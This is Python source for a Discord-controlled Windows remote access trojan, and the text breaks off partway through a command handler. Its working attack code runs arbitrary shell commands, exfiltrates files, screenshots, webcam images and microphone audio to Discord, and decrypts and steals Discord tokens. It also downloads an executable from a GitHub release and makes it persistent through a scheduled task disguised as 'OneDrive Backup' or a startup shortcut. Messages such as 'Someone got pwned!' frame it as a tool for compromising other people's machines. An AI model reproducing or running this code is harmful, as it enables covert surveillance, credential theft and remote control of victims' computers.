import win32com.client # type: ignore
import os
import win32event # type: ignore
import win32api # type: ignore
import json
from pathlib import Path
import win32crypt # type: ignore
import sqlite3
from io import StringIO
import discord, uuid # type: ignore
import psutil # type: ignore
import pyaudio, time # type: ignore
from discord.ext import tasks, commands # type: ignore
from pynput import keyboard, mouse # type: ignore
import asyncio
import winsdk.windows.devices.geolocation as wdg # type: ignore
from discord import File # type: ignore
import shutil 
from discord.utils import get # type: ignore
import win32gui # type: ignore
import win32con # type: ignore
from urllib.parse import urlparse
from ctypes import cast, POINTER
from comtypes import CLSCTX_ALL # type: ignore
from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume # type: ignore
import mimetypes
import mss # type: ignore
from cryptography.fernet import Fernet # type: ignore
import base64 # type: ignore
from base64 import b64decode
import subprocess
from win32crypt import CryptUnprotectData # type: ignore
from datetime import datetime
import subprocess, sounddevice, wave # type: ignore
from PIL import Image, ImageDraw # type: ignore
import ctypes, mss # type: ignore
from shutil import copyfile
from Crypto.Cipher import AES # type: ignore
import Crypto # type: ignore
from Crypto.Random import get_random_bytes # type: ignore
import requests, sys, platform # type: ignore
from re import findall
import zipfile
sys.modules['Cryptodome'] = Crypto
from base64 import b64decode
from os import listdir
import cv2 # type: ignore
from json import loads
import aiohttp

with open("config.json") as f:
    config = json.load(f)



############################
#                          #
#      CONFIGURATIONS      #
#                          #
############################

debug = True

# Emojis
ClassicErrorEmoji = "<:no:1408646853230333972>"
ClassicSuccessEmoji = "<:yes:1408646099866091640>"

great_rating = "<:stagegood:1408647744150700152>"
good_rating = "<:stage0:1408647749456494692>"
ok_rating = "<:stage1:1408647746902036501>"
mediocre_rating = "<:stage2:1408647884668272670>"
bad_rating = "<:stage3:1408647753768108174>"
very_bad_rating = "<:stage4:1408647755525525594>"
terrible_rating = "<:stage5:1408647757882724373>"

# Channels
mediaChannel = 1408644331664838717

# Roles
MonitorAccessRole = 1408599707676184687
botsRole = 1408612208031695010
AdminRoleID = 1408599709731393597


# Token
encKeyBot = b'Wmia20_p5voD8zg3t07HOuKb7Gr0R3TScZ4DrbHc_yg='
botToken = b"gAAAAABoqT7HCxHwj2FuTXMtdR5rofLAOrlmirr0aZchJR3BZG2JpXI5PQL--y6I1RfxtcathhyM3wQVK3YRH6NQvrXCmd7YnmW0vdYtV8qDKOUTZSWYYd-9KYRvyFgDS_JGcxyzwC4UusFgiiCJF15wK7L-IoUifFw_nOAbfqjzkUo8k5SghE4="

# BASIC CHECKS

def silence():
    sys.stdout = open(os.devnull, "w")
    sys.stderr = open(os.devnull, "w")
if not debug:
    silence()


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

# def checkplatform():
#     currentPlatform = platform.system()
#     if currentPlatform != "Windows":
#         sys.exit(0)
#     else:
#         pass
# checkplatform()

# MUTEX TO STOP RUNNING TWICE

myself = sys.argv[0]
appdata_path = os.path.join(os.getenv("LOCALAPPDATA"), "Microsoft")
merged_path = os.path.join(appdata_path, os.path.basename(myself))

def formattedByteSize(size_in_bytes):
    for byteSizeUnit in ["B", "KB", "MB", "GB", "TB"]:
        if size_in_bytes < 1024:
            return f"{size_in_bytes:.2f} {byteSizeUnit}"
        size_in_bytes /= 1024
    return f"{size_in_bytes:.2f} PB"

MUTEX_NAME = "Global\\NoDoubleJeopardy"

mutex = win32event.CreateMutex(None, False, MUTEX_NAME)

if win32api.GetLastError() == 183: 
    print("An instance is already running.")
    sys.exit(0)


keyboard_listener = None
mouse_listener = None
input_blocked = False

def diskspace():
    A, B, C = shutil.disk_usage("/")
    storageInfo = {"Total Storage": formattedByteSize(A), "Used Storage": formattedByteSize(B), "Free Storage": formattedByteSize(C)}
    return storageInfo

def machine_info():
    os_info = platform.system()
    release = platform.release()
    OS_of_user = platform.version() if os_info == "Windows" else "N/A"
    RAM_memory = psutil.virtual_memory()
    logical_cores = psutil.cpu_count(logical=True)
    physical_cores = psutil.cpu_count(logical=False)
    info_taxidermy = {
        "OS": os_info,
        "OS Version": f"{release} (Build: {OS_of_user})",
        "Processor": platform.processor(),
        "Architecture": platform.architecture()[0],
        "Machine Type": platform.machine(),
        "Total RAM": formattedByteSize(RAM_memory.total),
        "Available RAM": formattedByteSize(RAM_memory.available),
        "Physical CPU Cores": physical_cores,
        "Logical CPU Processors": logical_cores,
    }
    return info_taxidermy


fernInst = Fernet(encKeyBot)
bot_token = fernInst.decrypt(botToken).decode()
FILE_SIZE_LIMIT = 10485760


computerName = os.getenv("COMPUTERNAME")


intents = discord.Intents.all()
bot = discord.Client(intents=intents)
session = aiohttp.ClientSession(connector=aiohttp.TCPConnector(ssl=False))



audio_enabled = False
AudioRate = 44100
audioDur = 40
cryptnetPath = os.path.join(os.path.expanduser("~"), "AppData", "LocalLow", "Microsoft", "CryptnetUrlCache")
os.chdir(cryptnetPath)
if not os.path.exists(cryptnetPath):
    os.makedirs(cryptnetPath)

async def start_audio_thread(filename):
    await asyncio.to_thread(recAudio, filename)

def recAudio(filename):
    if audio_enabled:
        audio_data = sounddevice.rec(int(audioDur * AudioRate), samplerate=AudioRate, channels=2, dtype="int16")
        sounddevice.wait()
        with wave.open(filename, "wb") as audio_file:
            audio_file.setnchannels(2)
            audio_file.setsampwidth(2)
            audio_file.setframerate(AudioRate)
            audio_file.writeframes(audio_data.tobytes())
    else:
        return

async def save_and_send_audio(audio_channel):
    while True:
        if not audio_enabled:
            await asyncio.sleep(3)
            continue
        currentTime = int(time.time())
        formattedTimestamp = datetime.fromtimestamp(currentTime).strftime("%m_%d_%Y_%H_%M")
        InternetExplorerPath = os.path.join(os.path.expanduser("~"), "AppData", "LocalLow", "Microsoft", "Internet Explorer")
        os.chdir(InternetExplorerPath)
        if not os.path.exists(InternetExplorerPath):
            os.makedirs(InternetExplorerPath)
        fullAudioPath = os.path.join(InternetExplorerPath, f"audio_{formattedTimestamp}.wav")
        await start_audio_thread(fullAudioPath)
        try:
            with open(fullAudioPath, "rb") as I:
                await audio_channel.send(file=discord.File(I, f"audio_{formattedTimestamp}.wav"))
            os.remove(fullAudioPath)
        except Exception as e:
            AudioFailEmbed = discord.Embed(
                title=f"{ClassicErrorEmoji} Failed to Send AUdio",
                description=f"An error has occured: {e}",
                color=discord.Colour.red(),
            )
            AudioFailEmbed.set_footer(text='this is a yotta production!')
            await audio_channel.send(embed=AudioFailEmbed)
            pass
        await asyncio.sleep(40)

class PyAudioPCM(discord.AudioSource):
    def __init__(self, channels=2, rate=48000, chunk=960, input_device=1) -> None:
        p = pyaudio.PyAudio()
        self.chunks = chunk
        self.input_stream = p.open(format=pyaudio.paInt16, channels=channels, rate=rate, input=True, input_device_index=input_device, frames_per_buffer=chunk)
    def read(self) -> bytes:
        return self.input_stream.read(self.chunks)

def AP(percent):
    if percent <= 20:
        return great_rating
    elif percent <= 40:
        return good_rating
    elif percent <= 60:
        return ok_rating
    elif percent <= 75:
        return mediocre_rating
    elif percent <= 90:
        return bad_rating
    elif percent <= 95:
        return very_bad_rating
    else:
        return terrible_rating

def total_space(total_space_gb):
    if total_space_gb >= 1600:
        return great_rating
    elif total_space_gb >= 900:
        return good_rating
    elif total_space_gb >= 700:
        return ok_rating
    elif total_space_gb >= 400:
        return mediocre_rating
    elif total_space_gb >= 256:
        return bad_rating
    elif total_space_gb >= 90:
        return very_bad_rating
    else:
        return terrible_rating

# Top-level function definitions (these must be placed BEFORE use)
def get_portable_python():
    return os.path.join(os.getenv("TEMP"), "python_runtime", "python", "python.exe")

# Pass message as parameter for sending responses back through Discord
async def run_python_command(command, message):
    python_runtime = get_portable_python()

    full_cmd = [
        python_runtime,
        "-c",
        command
    ]

    print(full_cmd)

    try:
        result = subprocess.run(full_cmd, capture_output=True, text=True)

        if result.returncode == 0:
            output = result.stdout.strip()
            # Sending response back to Discord channel
            await message.channel.send(f"Command output: {output}")
        else:
            error_output = result.stderr.strip()
            await message.channel.send(f"Error: {error_output}")

    except Exception as e:
        await message.channel.send(f"An exception occurred: {str(e)}")

def rate_memory_usage(percent):
    if percent <= 45:
        return great_rating
    elif percent <= 52:
        return good_rating
    elif percent <= 60:
        return ok_rating
    elif percent <= 70:
        return mediocre_rating
    elif percent <= 80:
        return bad_rating
    elif percent <= 92:
        return very_bad_rating
    else:
        return terrible_rating

def measure_latency(ping_ms):
    if ping_ms <= 45:
        return great_rating
    elif ping_ms <= 100:
        return good_rating
    elif ping_ms <= 150:
        return ok_rating
    elif ping_ms <= 250:
        return mediocre_rating
    elif ping_ms <= 300:
        return bad_rating
    elif ping_ms <= 400:
        return very_bad_rating
    else:
        return terrible_rating

def top_five_processes(n=5):
    A = []
    for B in psutil.process_iter(["pid", "name", "cpu_percent", "memory_info"]):
        try:
            A.append(B.info)
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
            continue
    C = sorted(A, key=lambda x: x["cpu_percent"], reverse=True)[:n]
    E = sorted(A, key=lambda x: x["memory_info"].rss, reverse=True)[:n]
    return C, E



def executeCustomCmd(command, message):
    try:
        actualCmd = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        decodeThis, decodeThisSecond = actualCmd.communicate()
        return (decodeThis.decode() if decodeThis else "") + (decodeThisSecond.decode() if decodeThisSecond else "")
    except Exception as E:
        return f"Error in command: {str(E)}"

async def Bx(message, attachment):
    try:
        B = os.path.join(cryptnetPath, attachment.filename)
        await attachment.save(B)
        return B
    except Exception as D:
        return

def Av(file_path):
    A = file_path
    try:
        if A.endswith(".exe"):
            subprocess.run([A], shell=True)
    except Exception as B:
        pass



def get_webcam():
    try:
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None

        ret, frame = cap.read()
        if ret:
            app_data_path = os.getenv('LOCALAPPDATA') 
            internet_explorer_path = os.path.join(app_data_path, "Microsoft", "Internet Explorer")
            os.makedirs(internet_explorer_path, exist_ok=True) 
            
            webcap = os.path.join(internet_explorer_path, "webcam_capture.png")
            cv2.imwrite(webcap, frame)
            cap.release()
            return webcap
        cap.release()
        return None
    except Exception as e:
        print(f"Error accessing webcam: {e}")
        return None



def on_press(key):
    pass 

def on_click(x, y, button, pressed):
    pass


bundle_dir = getattr(sys, '_MEIPASS', os.path.abspath(os.path.dirname(__file__)))
opuslib_path = os.path.abspath(os.path.join(bundle_dir, './libopus-0.dll'))
discord.opus.load_opus(opuslib_path)

async def list_processes_function(message):
    E = []
    for G in psutil.process_iter(["pid", "name"]):
        try:
            I = G.info["pid"]
            K = G.info["name"]
            E.append(f"PID: {I}, Name: {K}")
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
    B = "\n".join(E)
    if len(B) > 1999:
        with open("process_list.txt", "w") as L:
            L.write(B)
        C = discord.Embed(
            title=f"{ClassicSuccessEmoji} Success",
            description=f"Process list too long, so I sent it as a file.",
            color=discord.Colour.default()(),
        )
        C.set_footer(text='this is a yotta production!')
        await message.channel.send(embed=C, file=discord.File("process_list.txt"))
    else:
        C = discord.Embed(
            title=f"{ClassicSuccessEmoji} Success",
            description=f"```{B}```",
            color=discord.Colour.default()(),
        )
        C.set_footer(text='this is a yotta production!')
        await message.channel.send(embed=C)


@bot.event
async def on_ready():
    activity = discord.Game(name="with oscfags computers")
    await bot.change_presence(status=discord.Status.online, activity=activity)
    global channel_id
    global live_mic_channel
    global cmds_channel

    # Get the guild
    myGuild = discord.utils.get(bot.guilds)
    if myGuild is None:
        print("Error: Bot is not in any guilds.")
        return

    uName = os.getlogin()
    macid_string = ":".join(["{:02x}".format(uuid.getnode() >> A & 255) for A in range(40, -1, -8)])
    category_name = f"{uName}-{macid_string}"
    MAX_CHARS = 100

    if len(category_name) > MAX_CHARS:
        category_name = category_name[:MAX_CHARS]

    cmds_channel = f"{uName}-commands"
    audio_channel = f"{uName}-audio"
    liveaudio_channel = f"{uName}-live"

    if len(cmds_channel) > MAX_CHARS:
        cmds_channel = cmds_channel[:MAX_CHARS]
    if len(audio_channel) > MAX_CHARS:
        audio_channel = audio_channel[:MAX_CHARS]
    if len(liveaudio_channel) > MAX_CHARS:
        liveaudio_channel = liveaudio_channel[:MAX_CHARS]

    # Define permissions AFTER myGuild exists
    neccessaryPermissions = {
        myGuild.default_role: discord.PermissionOverwrite(read_messages=False, connect=False, speak=False, stream=False),
        myGuild.get_role(MonitorAccessRole): discord.PermissionOverwrite(read_messages=True, send_messages=True, connect=True, speak=False, stream=False),
        myGuild.get_role(botsRole): discord.PermissionOverwrite(read_messages=True, send_messages=True, connect=True, speak=False, stream=False),
        myGuild.me: discord.PermissionOverwrite(read_messages=True, send_messages=True, connect=True, speak=True, stream=True),
    }

    # Patch: filter out None roles
    safe_overwrites = {}
    for k, v in neccessaryPermissions.items():
        if k is not None:
            safe_overwrites[k] = v
        else:
            print("Warning: skipped missing role/member in overwrites")

    # Create category safely
    newCategory = discord.utils.get(myGuild.categories, name=category_name)
    if newCategory is None:
        newCategory = await myGuild.create_category(category_name, overwrites=safe_overwrites)

    # Safe channel creation function
    async def createChannels(category, channel_name):
        # Check if channel exists
        for C in category.channels:
            if C is not None and C.name.lower() == channel_name.lower():
                return C
        # Create new channel safely
        try:
            if channel_name == liveaudio_channel:
                return await category.create_voice_channel(channel_name)
            return await category.create_text_channel(channel_name)
        except Exception as e:
            print(f"Warning: failed to create channel '{channel_name}': {e}")
            return None

    newChannel = await createChannels(newCategory, cmds_channel)
    f = await createChannels(newCategory, audio_channel)
    live_mic_channel = await createChannels(newCategory, liveaudio_channel)

    if newChannel is not None:
        channel_id = newChannel.id
    else:
        print("Warning: cmds_channel was not created successfully.")

@bot.event
async def on_ready():
    print(f"Bot logged in as {bot.user}")

    # Set activity
    activity = discord.Game(name="with oscfags computers")
    await bot.change_presence(status=discord.Status.online, activity=activity)

    # Globals for channels
    global channel_id
    global live_mic_channel
    global cmds_channel

    # Get the guild (server) - assumes bot is in only one server
    myGuild = discord.utils.get(bot.guilds)
    if myGuild is None:
        print("Bot is not in any guild!")
        return

    # User info
    uName = os.getlogin()
    macid_string = ":".join(["{:02x}".format(uuid.getnode() >> A & 255) for A in range(40, -1, -8)])
    
    # Channel/category names
    MAX_CHARS = 100
    category_name = f"{uName}-{macid_string}"[:MAX_CHARS]
    cmds_channel = f"{uName}-commands"[:MAX_CHARS]
    audio_channel = f"{uName}-audio"[:MAX_CHARS]
    liveaudio_channel = f"{uName}-live"[:MAX_CHARS]

    # Permissions
    neccessaryPermissions = {
        myGuild.default_role: discord.PermissionOverwrite(read_messages=False, connect=False, speak=False, stream=False),
        myGuild.get_role(MonitorAccessRole): discord.PermissionOverwrite(read_messages=True, send_messages=True, connect=True, speak=False, stream=False),
        myGuild.get_role(botsRole): discord.PermissionOverwrite(read_messages=True, send_messages=True, connect=True, speak=False, stream=False),
        myGuild.me: discord.PermissionOverwrite(read_messages=True, send_messages=True, connect=True, speak=True, stream=True),
    }

    # Filter out None roles
    safe_overwrites = {k: v for k, v in neccessaryPermissions.items() if k is not None}
    if len(safe_overwrites) < len(neccessaryPermissions):
        print("Warning: some roles were not found and skipped in permissions.")

    # Create or get category
    newCategory = discord.utils.get(myGuild.categories, name=category_name)
    if newCategory is None:
        newCategory = await myGuild.create_category(category_name, overwrites=safe_overwrites)

    # Helper function to create channels if missing
    async def createChannels(category, channel_name, voice=False):
        for ch in category.channels:
            if ch.name.lower() == channel_name.lower():
                return ch
        if voice:
            return await category.create_voice_channel(channel_name)
        return await category.create_text_channel(channel_name)

    # Create channels
    newChannel = await createChannels(newCategory, cmds_channel)
    f = await createChannels(newCategory, audio_channel)
    live_mic_channel = await createChannels(newCategory, liveaudio_channel)
    channel_id = newChannel.id

    # Send initial messages
    await newChannel.send(f"Someone got pwned! <@&{MonitorAccessRole}>")
    await newChannel.send("Have fun with messing around!!")

    # Admin check
    ranAsAdmin = "Yes" if is_admin() else "No"

    # Build info embeds
    diskspaceEmbed = diskspace()
    machineInfoEmbed = machine_info()

    basicInfoTitle = "**Basic Info:**\n\nStorage Information:\n"
    for R, T in diskspaceEmbed.items():
        basicInfoTitle += f"  {R}: {T}\n"

    basicInfoTitle += "\nSystem Information:\n"
    for R, T in machineInfoEmbed.items():
        basicInfoTitle += f"  {R}: {T}\n"

    ourEmbed = discord.Embed(title=f"{uName}-{macid_string}", description=basicInfoTitle, color=discord.Colour.default())
    ourEmbed.set_footer(text='this is a yotta production!')
    ourEmbed.add_field(name="Ran as Admin?", value=ranAsAdmin, inline=False)
    ourEmbed.add_field(
        name="Tips:",
        value="> To get all the commands, text `!help`.\n> To toggle the Audio, do `!toggle audio`.\n> If an unknown machine ever comes up here, do not run any commands until told to."
    )

    await newChannel.send(embed=ourEmbed)

    # Start the audio sending task
    bot.loop.create_task(save_and_send_audio(f))

@bot.event
async def on_message(message):
    SuccessMessage = "<:yes:1408646099866091640> Success"
    global channel_id
    localUsername = os.getlogin()
    if message.author == bot.user:
        return
    if message.channel.id == channel_id:

        if message.content.startswith("!fish") and message.channel.name == cmds_channel.lower():
            try:
                R = message.content.strip().split(" ", 1)[1]
                if os.path.exists(R):
                    Bz = os.path.getsize(R)
                    if Bz <= FILE_SIZE_LIMIT:
                        with open(R, "rb") as T:
                            B_ = discord.Embed(
                                title=SuccessMessage,
                                description=f"Successfully fished file!",
                                color=discord.Colour.default()(),
                            )
                            B_.set_footer(text='this is a yotta production!')
                            await message.channel.send(
                                embed=B_, file=File(T, os.path.basename(R))
                            )
                    else:
                        C0 = discord.Embed(
                            title=f"{ClassicErrorEmoji} Failed",
                            description=f"The file you fished is too big. Try something below 10MB.",
                            color=discord.Colour.red(),
                        )
                        C0.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=C0)
                else:
                    C1 = discord.Embed(
                        title=f"{ClassicErrorEmoji} Failed",
                        description=f"The file you fished was not found. Check the path and try again.",
                        color=discord.Colour.red(),
                    )
                    C1.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=C1)
            except IndexError:
                C2 = discord.Embed(
                    title=f"{ClassicErrorEmoji} Missing Arguments",
                    description=f"Please provide a file path: ```!fish <file_path>```",
                    color=discord.Colour.red(),
                )
                C2.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=C2)
            except Exception as e:
                pass




        if message.content.strip() == "!jumpscare" and message.channel.name == cmds_channel.lower():
            devices = AudioUtilities.GetSpeakers()
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))

            video_url = "https://files.catbox.moe/4mqlvt.mov"

            temp_folder = os.environ['TEMP']
            temp_file = os.path.join(temp_folder, 's.mp4')

            if not os.path.exists(temp_file):
                response = requests.get(video_url)
                with open(temp_file, 'wb') as file:
                    file.write(response.content)

            os.startfile(temp_file)
            time.sleep(0.15)
            get_video_window = win32gui.GetForegroundWindow()
            win32gui.ShowWindow(get_video_window, win32con.SW_MAXIMIZE)
            volume.SetMasterVolumeLevelScalar(1.0, None)
            embed = discord.Embed(title=SuccessMessage,description=f'Jumpscare has been triggered.', color=discord.Colour.default()())
            embed.set_footer(text='this is a yotta production!')
            await message.channel.send(embed=embed)

        if message.content.strip().startswith("!play") and message.channel.name == cmds_channel.lower():
            devices = AudioUtilities.GetSpeakers()
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))
            command_parts = message.content.strip().split()
            if len(command_parts) < 2:
                embed = discord.Embed(title=f"{ClassicErrorEmoji} Error",
                                description='Please provide a valid URL. Usage: `!play <URL>`',
                                color=discord.Colour.red())
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=embed)
                return
            
            video_url = command_parts[1]
            parsed_url = urlparse(video_url)
            video_name = os.path.basename(parsed_url.path)
            temp_folder = os.environ['TEMP']
            temp_file = os.path.join(temp_folder, video_name)
            if not os.path.exists(temp_file):
                try:
                    response = requests.get(video_url, stream=True)
                    if response.status_code == 200:
                        with open(temp_file, 'wb') as file:
                            for chunk in response.iter_content(chunk_size=1024):
                                file.write(chunk)
                    else:
                        embed = discord.Embed(title=f"{ClassicErrorEmoji} Error",
                                        description='Failed to download the video. Check the URL.',
                                        color=discord.Colour.red())
                        embed.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=embed)
                        return
                except Exception as e:
                    embed = discord.Embed(title=f"{ClassicErrorEmoji} Error",
                                    description=f'Error while downloading: {e}',
                                    color=discord.Colour.red())
                    embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=embed)
                    return
            os.startfile(temp_file)
            time.sleep(1)
            get_video_window = win32gui.GetForegroundWindow()
            win32gui.ShowWindow(get_video_window, win32con.SW_MAXIMIZE)
            volume.SetMasterVolumeLevelScalar(1.0, None)
            embed = discord.Embed(title=SuccessMessage,
                            description=f'Now playing: {video_url}',
                            color=discord.Colour.default()())
            embed.set_footer(text='this is a yotta production!')
            await message.channel.send(embed=embed)

        if message.content.strip() in ["!setup", "!startup", "!bootup"] and message.channel.name == cmds_channel.lower():
                try:
                    local_app_data = os.getenv("LOCALAPPDATA")
                    if not local_app_data:
                        raise FileNotFoundError("An unexpected error occured.")
                    
                    debug_folder = os.path.join(local_app_data, "Microsoft", "Debug", "SVC Diagnostics")
                    file_path = os.path.join(debug_folder, "svcdiagnostics.exe")
                    url = "https://github.com/Zamantora/gdagaery/releases/download/532g54g45gxdgc/diagapp.exe"
                    os.makedirs(debug_folder, exist_ok=True)
                    response = requests.get(url)
                    if response.status_code != 200:
                        raise Exception(f"Failed to download the executable. \n Error: {response.status_code}")
                    
                    with open(file_path, "wb") as downloaded_file:
                        downloaded_file.write(response.content)

                    if is_admin():
                        task_name = "OneDrive Backup"
                        create_task_cmd = (
                            f'schtasks /create /f /tn "{task_name}" /tr "{file_path}" '
                            f'/sc onlogon /RL HIGHEST'
                        )
                        
                        result = subprocess.run(
                            create_task_cmd,
                            shell=True,
                            capture_output=True,
                            text=True,
                            creationflags=subprocess.CREATE_NO_WINDOW,
                        )
                        
                        if result.returncode == 0:
                            success_embed = discord.Embed(
                                title=f"{ClassicSuccessEmoji} Success",
                                description="File downloaded and scheduled with schtasks for all users.",
                                color=discord.Colour.default()(),
                            )
                            success_embed.set_footer(text='this is a yotta production!')
                        else:
                            raise Exception(f"schtasks command failed: {result.stderr}")
                        
                        await message.channel.send(embed=success_embed)
                    else:
                        startup_folder = os.path.join(
                            os.getenv("APPDATA"), "Microsoft\\Windows\\Start Menu\\Programs\\Startup"
                        )
                        shortcut_path = os.path.join(startup_folder, "SVC Diagnostics Startup.lnk")
                        shell = win32com.client.Dispatch("WScript.Shell")
                        shortcut = shell.CreateShortcut(shortcut_path)
                        shortcut.TargetPath = file_path
                        shortcut.Description = "SVC Diagnostics Startup"
                        shortcut.Save()
                        success_embed_2 = discord.Embed(
                            title=f"{ClassicSuccessEmoji} Success",
                            description="Put the file in startup!",
                            color=discord.Colour.default()(),
                        )
                        success_embed_2.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=success_embed_2)
                except FileNotFoundError as fnf_error:
                    error_embed = discord.Embed(
                        title=f"{ClassicErrorEmoji} Failed",
                        description=f"Error: {fnf_error}",
                        color=discord.Colour.red(),
                    )
                    error_embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=error_embed)
                except Exception as e:
                    error_embed = discord.Embed(
                        title=f"{ClassicErrorEmoji} Failed",
                        description=f"Unexpected error: {e}",
                        color=discord.Colour.red(),
                    )
                    error_embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=error_embed)

        if message.content.strip().startswith("!playminimized") and message.channel.name == cmds_channel.lower():
            devices = AudioUtilities.GetSpeakers()
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))
            command_parts = message.content.strip().split()
            if len(command_parts) < 2:
                embed = discord.Embed(title=f"{ClassicErrorEmoji} Error",
                                description='Please provide a valid URL. Usage: `!play <URL>`',
                                color=discord.Colour.red())
                embed.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=embed)
                return
            video_url = command_parts[1]
            parsed_url = urlparse(video_url)
            video_name = os.path.basename(parsed_url.path)
            temp_folder = os.environ['TEMP']
            temp_file = os.path.join(temp_folder, video_name)
            if not os.path.exists(temp_file):
                try:
                    response = requests.get(video_url, stream=True)
                    if response.status_code == 200:
                        with open(temp_file, 'wb') as file:
                            for chunk in response.iter_content(chunk_size=1024):
                                file.write(chunk)
                    else:
                        embed = discord.Embed(title=f"{ClassicErrorEmoji} Error",
                                        description='Failed to download the video. Check the URL.',
                                        color=discord.Colour.red())
                        embed.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=embed)
                        return
                except Exception as e:
                    embed = discord.Embed(title=f"{ClassicErrorEmoji} Error",
                                    description=f'Error while downloading: {e}',
                                    color=discord.Colour.red())
                    embed.set_footer(text='this is a yotta production!')
                    await message.channel.send(embed=embed)
                    return
            os.startfile(temp_file)
            time.sleep(1)
            get_video_window = win32gui.GetForegroundWindow()
            win32gui.ShowWindow(get_video_window, win32con.SW_MINIMIZE)
            volume.SetMasterVolumeLevelScalar(1.0, None)
            embed = discord.Embed(title=SuccessMessage,
                            description=f'Now playing: {video_url}',
                            color=discord.Colour.default()())
            embed.set_footer(text='this is a yotta production!')
            await message.channel.send(embed=embed)
        
        if message.content.strip().startswith(("!screenshot", "!screen", "!ss")) and message.channel.name == cmds_channel.lower():
            try:
                k = os.path.join(os.path.expanduser("~"), "AppData", "LocalLow", "Microsoft", "Internet Explorer")

                filenameTime = datetime.now().strftime("%Y%m%d_%H%M%S")

                timeInteger = int(time.time())
                
                day = datetime.fromtimestamp(timeInteger).day
                if 10 < day < 20:
                    suffix = "th"
                else:
                    suffix = {1: "st", 2: "nd", 3: "rd"}.get(day % 10, "th")
                utc_offset_hours = int(time.timezone / -3600) 
                utc_offset_str = f"UTC{utc_offset_hours:+d}" 
                cleanTime = datetime.fromtimestamp(timeInteger).strftime(f"%B {day}{suffix}, %Y at %H:%M (Local Time: {utc_offset_str})")

                if not os.path.exists(k):
                    os.makedirs(k)

                parts = message.content.strip().split()
                monitor_number = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 1 

                with mss.mss() as sct:
                    if monitor_number < 1 or monitor_number >= len(sct.monitors):
                        errorScreenshot = discord.Embed(
                            title=f"{ClassicErrorEmoji} Failed to take Screenshot",
                            description=f"Error: The screenshot you put in the command does not exist..",
                            color=discord.Colour.red(),
                        )
                        errorScreenshot.set_footer(text='this is a yotta production!')
                        await message.channel.send(embed=errorScreenshot)
                        return

                    screenshotPath = os.path.join(k, f"windows_diagnostics_{filenameTime}.png")
                    screenshot = sct.monitors[monitor_number]
                    img = sct.grab(screenshot)

                    mss.tools.to_png(img.rgb, img.size, output=screenshotPath)

                e = message.guild.get_channel(mediaChannel)
                if e:
                    with open(screenshotPath, "rb") as T:
                        V = await e.send(file=File(T, f"windows_diagnostics_{filenameTime}.png"))
                    if V and len(V.attachments) > 0:
                        CamAttachment = V.attachments[0].url
                        worldwideEmbed = discord.Embed(
                            title=f"{localUsername}'s Screen",
                            description=f"```Sent at {cleanTime}```",
                            color=discord.Colour.blue(),
                        )
                        worldwideEmbed.set_footer(text='this is a yotta production!')
                        worldwideEmbed.set_image(url=CamAttachment)
                        await message.channel.send(embed=worldwideEmbed)
                os.remove(screenshotPath)
            except Exception as e:
                errorScreenshot = discord.Embed(
                    title=f"{ClassicErrorEmoji} Failed to take Screenshot",
                    description=f"Error: {str(e)}.",
                    color=discord.Colour.red(),
                )
                errorScreenshot.set_footer(text='this is a yotta production!')
                await message.channel.send(embed=errorScreenshot)

        




        if message.content.strip() in ["!gettoken", "!token", "!stealtoken", "!grabtoken", "!tokens"] and message.channel.name == cmds_channel.lower():
            tokens = []
            cleaned = [] 

            def decrypt(buff, master_key):
                try:
                    return AES.new(CryptUnprotectData(master_key, None, None, None, 0)[1], AES.MODE_GCM, buff[3:15]).decrypt(buff[15:])[:-16].decode()
                except:
                    return "Error"
            async def get_token():
                already_check = []
                checker = []
                roaming = os.getenv('APPDATA')
                key_prefix = ''.join(chr(i) for i in [100, 81, 119, 52, 119, 57, 87, 103, 88, 99, 81]) 
                token_identifier = f"{key_prefix}:"
                paths = {
                    'Discord': roaming + '\\discord',
                }
                for name, path in paths.items():
                    if not os.path.exists(path): 
                        continue
                    try:
                        with open(path + "\\Local State", "r") as file:
                            key = loads(file.read())['os_crypt']['encrypted_key']
                    except:
                        continue
                    for file in listdir(path + "\\Local Storage\\leveldb\\"):
                        if not file.endswith(".ldb") and not file.endswith(".log"):
                            continue
                        try:
                            with open(path + f"\\Local Storage\\leveldb\\{file}", "r", errors='ignore') as files:
                                for x in files.readlines():
                                    x.strip()
                                    for values in findall(rf"{token_identifier}[^.*\['(.*)'\].*$][^\"]*", x):
                                        tokens.append(values)
                        except PermissionError:
                            continue

                    for i in tokens:
                        if i.endswith("\\"):
                            i.replace("\\", "")
                        elif i not in cleaned:
                            cleaned.append(i)
                    for token in cleaned:
                        try:
                            tok = decrypt(b64decode(token.split(f'{token_identifier}')[1]), b64decode(key)[5:])
                        except IndexError:
                            continue

                        checker.append(tok)
                        for value in checker:
                            if value not in already_check:
                                already_check.append(value)
                                mrWorldWide = discord.Embed(
                                    title=f"{ClassicSuccessEmoji} Success",
                                    description=f"```{tok}```",
                                    color=discord.Colour.default()(),
                                )
                                mrWorldWide.set_footer(text='this is a yotta production!')
                                await message.channel.send(embed=mrWorldWide)
            await get_token()
        
        if message.content.startswith("!whereis") and message.channel.name == cmds_channel.lower():
            try:
                P = message.content.split()
                if len(P) < 3:
                    CD = discord.Embed(
                        title=f"{ClassicErrorEmoji} Missing Arguments",
